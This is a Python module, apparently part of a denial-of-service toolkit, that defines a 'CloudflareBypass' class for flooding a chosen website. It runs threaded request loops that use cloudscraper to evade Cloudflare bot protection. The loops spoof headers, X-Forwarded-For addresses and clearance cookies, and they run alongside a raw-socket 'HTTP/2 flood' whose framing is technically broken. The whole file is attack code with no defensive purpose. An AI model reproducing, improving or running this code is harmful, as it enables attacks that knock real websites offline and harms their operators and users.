# methods/cloudflare_bypass.py
import cloudscraper
import random
import threading
import time
import socket
import ssl
from urllib.parse import urlparse

class CloudflareBypass:
    def __init__(self, target, duration, threads):
        self.target = target
        self.duration = duration
        self.threads = threads
        self.running = False
        parsed = urlparse(target)
        self.host = parsed.netloc
        self.path = parsed.path if parsed.path else "/"
        
    def get_random_headers(self):
        user_agents = [
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:121.0) Gecko/20100101 Firefox/121.0",
            "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
            "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
            "Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1"
        ]
        
        accept_languages = [
            "en-US,en;q=0.9",
            "fr-FR,fr;q=0.9,en;q=0.8",
            "de-DE,de;q=0.9,en;q=0.8",
            "es-ES,es;q=0.9,en;q=0.8",
            "ja-JP,ja;q=0.9,en;q=0.8"
        ]
        
        return {
            'User-Agent': random.choice(user_agents),
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,image/apng,*/*;q=0.8',
            'Accept-Language': random.choice(accept_languages),
            'Accept-Encoding': 'gzip, deflate, br',
            'Connection': 'keep-alive',
            'Upgrade-Insecure-Requests': '1',
            'Cache-Control': 'no-cache',
            'Pragma': 'no-cache',
            'Sec-Fetch-Dest': 'document',
            'Sec-Fetch-Mode': 'navigate',
            'Sec-Fetch-Site': 'none',
            'Sec-Fetch-User': '?1',
            'DNT': '1',
            'TE': 'trailers'
        }
    
    def bypass_attack(self):
        scraper = cloudscraper.create_scraper(
            browser={
                'browser': 'chrome',
                'platform': 'windows',
                'mobile': False
            },
            delay=10
        )
        
        params = {
            'v': random.randint(1, 10000),
            'cache': random.randint(1, 999999),
            't': int(time.time()),
            'r': random.randint(1000, 9999)
        }
        
        while self.running:
            try:
                headers = self.get_random_headers()
                
                # Add random referer
                referers = [
                    'https://www.google.com/',
                    'https://www.facebook.com/',
                    'https://twitter.com/',
                    'https://www.reddit.com/',
                    'https://www.bing.com/'
                ]
                headers['Referer'] = random.choice(referers)
                
                # Add random X-Forwarded-For
                headers['X-Forwarded-For'] = f"{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}"
                
                # Add random cookies
                headers['Cookie'] = f"session_id={random.randint(100000,999999)}; cf_clearance={random.randint(100000,999999)}"
                
                # Random request method
                if random.choice([True, False]):
                    response = scraper.get(
                        f"{self.target}?{random.randint(1,9999)}",
                        headers=headers,
                        params=params,
                        timeout=5
                    )
                else:
                    response = scraper.post(
                        self.target,
                        headers=headers,
                        data={'data': random.randint(1,999999)},
                        timeout=5
                    )
                
                # Update params for next request
                params['v'] = random.randint(1, 10000)
                params['cache'] = random.randint(1, 999999)
                
                time.sleep(random.uniform(0.1, 0.5))
                
            except Exception as e:
                time.sleep(0.5)
    
    def http2_flood(self):
        """HTTP/2 based flood for Cloudflare"""
        while self.running:
            try:
                # Create SSL context for HTTP/2
                context = ssl.create_default_context()
                context.set_alpn_protocols(['h2', 'http/1.1'])
                
                # Create socket
                sock = socket.create_connection((self.host, 443), timeout=5)
                ssl_sock = context.wrap_socket(sock, server_hostname=self.host)
                
                # Send HTTP/2 preface
                ssl_sock.send(b'PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n')
                
                # Send multiple requests
                for _ in range(50):
                    headers = self.get_random_headers()
                    request = f"GET {self.path} HTTP/2\r\n"
                    for key, value in headers.items():
                        request += f"{key}: {value}\r\n"
                    request += "\r\n"
                    
                    ssl_sock.send(request.encode())
                    time.sleep(0.01)
                
                ssl_sock.close()
                
            except:
                time.sleep(0.1)
    
    def start(self):
        self.running = True
        threads = []
        
        # Start bypass threads
        for _ in range(self.threads // 2):
            t = threading.Thread(target=self.bypass_attack)
            t.daemon = True
            threads.append(t)
            t.start()
        
        # Start HTTP/2 flood threads
        for _ in range(self.threads // 2):
            t = threading.Thread(target=self.http2_flood)
            t.daemon = True
            threads.append(t)
            t.start()
        
        time.sleep(self.duration)
        self.running = False
        
        for t in threads:
            t.join(timeout=2)